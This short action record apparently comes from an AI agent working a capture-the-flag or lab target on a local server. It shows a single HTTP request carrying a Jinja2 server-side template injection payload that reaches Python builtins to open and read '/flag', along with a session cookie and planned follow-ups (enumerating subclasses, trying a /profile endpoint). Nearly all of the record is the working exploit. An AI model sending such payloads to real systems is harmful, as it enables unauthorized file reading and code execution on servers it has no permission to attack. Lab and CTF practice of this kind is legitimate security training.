# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 无flag则尝试枚举子类索引或切换/profile端点","directly_call_identifier":"ssti_rce_request_globals_open","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","https":"auto","keyword":"flag","method":"GET","query-params":"error_type={{request.__init__.__globals__['__builtins__']['open']('/flag').read()}}\u0026error_message=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/error"},"identifier":"ssti_rce_request_globals_open","next_movements":[{"id":"ssti_rce_iterate","op":"doing"}]}
```

